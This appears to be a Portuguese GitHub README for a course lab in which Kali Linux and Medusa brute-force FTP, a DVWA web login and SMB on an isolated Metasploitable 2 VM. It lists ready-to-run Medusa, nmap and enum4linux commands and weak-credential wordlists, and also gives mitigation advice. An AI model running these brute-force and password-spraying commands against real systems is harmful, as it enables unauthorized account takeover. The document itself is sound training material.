# 🛡️ Ataques de Força Bruta com Kali Linux e Medusa

Documentação prática de um laboratório de segurança ofensiva, feito em ambiente
**isolado e controlado**, simulando ataques de força bruta contra três serviços
distintos — **FTP**, **formulário web (DVWA)** e **SMB** — usando **Kali Linux**
e a ferramenta **Medusa**, com enumeração de usuários via **enum4linux**.

> 📄 Relatório completo em PDF, com todas as capturas de tela e explicações:
> [`Relatorio_Forca_Bruta_Kali_Medusa.pdf`](./Relatorio_Forca_Bruta_Kali_Medusa.pdf)

---

## 🎯 Objetivo

Desafio de Cybersecurity (DIO): implementar, documentar e compartilhar um
projeto prático utilizando Kali Linux e o Medusa, em conjunto com ambientes
propositalmente vulneráveis (Metasploitable 2 e DVWA), para:

- Compreender ataques de força bruta em diferentes serviços (FTP, Web, SMB);
- Utilizar o Kali Linux e o Medusa para auditoria de segurança em ambiente controlado;
- Documentar processos técnicos de forma clara e estruturada;
- Reconhecer vulnerabilidades comuns e propor medidas de mitigação;
- Usar o GitHub como portfólio técnico.

> ⚠️ **Uso ético:** todos os testes foram feitos em VMs propositalmente
> vulneráveis (Metasploitable 2 / DVWA), isoladas em rede *host-only* no
> VirtualBox, sem acesso à internet. Nunca execute técnicas de força bruta
> contra sistemas sem autorização expressa.

---

## 🧪 Ambiente

| Máquina | Função | Detalhes |
|---|---|---|
| Kali Linux 2026.3 | Atacante | Nmap, Medusa, smbclient, enum4linux |
| Metasploitable 2 | Alvo vulnerável | IP `192.168.56.101` — FTP, SSH, HTTP, SMB |
| Rede | Host-only (VirtualBox) | `192.168.56.0/24`, sem saída para a internet |

---

## 🗺️ Fluxo do laboratório

1. **Reconhecimento** — verificação do IP do Kali (`ip a`) para confirmar que
   atacante e alvo estavam na mesma rede.
2. **Varredura de portas** — `nmap -n -sV -p 21,22,80,445,139 192.168.56.101`
   (a flag `-n` foi necessária para evitar erro de resolução DNS).
3. **Força bruta em FTP** — wordlists simples de usuários/senhas + Medusa
   (`-M ftp`), com validação manual do acesso via cliente `ftp`.
4. **Força bruta em formulário web (DVWA)** — Medusa com módulo HTTP
   (`-M http`), simulando requisições POST no formulário de login.
5. **Enumeração SMB** — `enum4linux -a` explorando sessão nula para listar
   usuários do sistema via RID cycling.
6. **Password spraying em SMB** — Medusa (`-M smbnt`) testando poucas senhas
   contra vários usuários, validado depois com `smbclient -L`.

Todos os comandos, prints e explicações passo a passo estão no
[relatório em PDF](./Relatorio_Forca_Bruta_Kali_Medusa.pdf).

---

## 🔎 Resultado da varredura Nmap

| Porta | Serviço | Versão |
|---|---|---|
| 21/tcp | FTP | vsFTPd 2.3.4 |
| 22/tcp | SSH | OpenSSH 4.7p1 Debian 8ubuntu1 |
| 80/tcp | HTTP | Apache httpd 2.2.8 (Ubuntu) DAV/2 |
| 139/445 tcp | NetBIOS-SSN / SMB | Samba smbd 3.X – 4.X (WORKGROUP) |

---

## 📁 Wordlists (`/wordlists`)

Wordlists simples, com credenciais fracas/padrão, usadas nos testes — ideais
para fins didáticos (não usar contra sistemas reais):

| Arquivo | Uso | Conteúdo |
|---|---|---|
| [`users_ftp.txt`](./wordlists/users_ftp.txt) | FTP (`medusa -U`) | user, msfadmin, admin, root |
| [`pass_ftp_web.txt`](./wordlists/pass_ftp_web.txt) | FTP e DVWA (`medusa -P` / `-p`) | 123456, password, qwerty, msfadmin |
| [`smb_users.txt`](./wordlists/smb_users.txt) | SMB password spray (`medusa -U`) | user, msfadmin, service |
| [`smb_senhas_spray.txt`](./wordlists/smb_senhas_spray.txt) | SMB password spray (`medusa -P`) | password, 123456, Welcome123, msfadmin |

> As listas de usuários do SMB foram reconstruídas a partir do terminal
> (parcialmente cortado nas capturas originais); confira e ajuste antes de
> reutilizar em outro laboratório.

---

## 🧰 Comandos principais

```bash
# Reconhecimento
ip a

# Varredura de portas e serviços
nmap -n -sV -p 21,22,80,445,139 192.168.56.101

# Força bruta em FTP
medusa -h 192.168.56.101 -U wordlists/users_ftp.txt -P wordlists/pass_ftp_web.txt -M ftp -t 6

# Validação manual do FTP
ftp 192.168.56.101

# Força bruta em formulário web (DVWA)
medusa -h 192.168.56.101 -U wordlists/users_ftp.txt -p wordlists/pass_ftp_web.txt -M http \
  -m PAGE:'/dvwa/login.php' \
  -m FORM:'username=^USER^&password=^PASS^&Login=Login' \
  -m 'FAIL=Login failed' -t 6

# Enumeração de usuários via sessão nula SMB
enum4linux -a 192.168.56.101 | tee enum4_output.txt

# Password spraying em SMB
medusa -h 192.168.56.101 -U wordlists/smb_users.txt -P wordlists/smb_senhas_spray.txt -M smbnt -t 2 -T 50

# Validação manual do SMB
smbclient -L //192.168.56.101 -U msfadmin
```

---

## 🛡️ Recomendações de mitigação

- **FTP:** preferir SFTP/FTPS; usar senhas fortes e únicas; `fail2ban` para
  limitar tentativas; restringir acesso por IP/firewall.
- **Autenticação web:** bloqueio progressivo de conta, CAPTCHA após
  tentativas falhas, *rate limiting* e MFA.
- **SMB/Samba:** desabilitar sessões nulas (*null sessions*); manter o Samba
  atualizado; restringir compartilhamentos; políticas de senha forte e
  bloqueio de conta.
- **Geral:** monitorar logs de autenticação com SIEM/IDS; segmentar a rede;
  princípio do menor privilégio; testes de intrusão periódicos em ambiente
  controlado.

---

## 📚 Aprendizados

Credenciais fracas/padrão e serviços mal configurados (sessões nulas no SMB,
formulários sem proteção contra automação, FTP sem controle de tentativas)
tornam ataques de força bruta extremamente eficazes e rápidos — reforçando a
importância de senhas fortes, bloqueio de conta, MFA e monitoramento
contínuo em ambientes reais.

---

## 🧷 Estrutura do repositório

```
.
├── README.md
├── Relatorio_Forca_Bruta_Kali_Medusa.pdf
└── wordlists/
    ├── users_ftp.txt
    ├── pass_ftp_web.txt
    ├── smb_users.txt
    └── smb_senhas_spray.txt
```

---

*Projeto feito como parte da formação em Cybersecurity da [DIO](https://www.dio.me/).
Laboratório executado inteiramente em ambiente isolado (VirtualBox, rede host-only),
usando VMs propositalmente vulneráveis (Metasploitable 2, DVWA).*
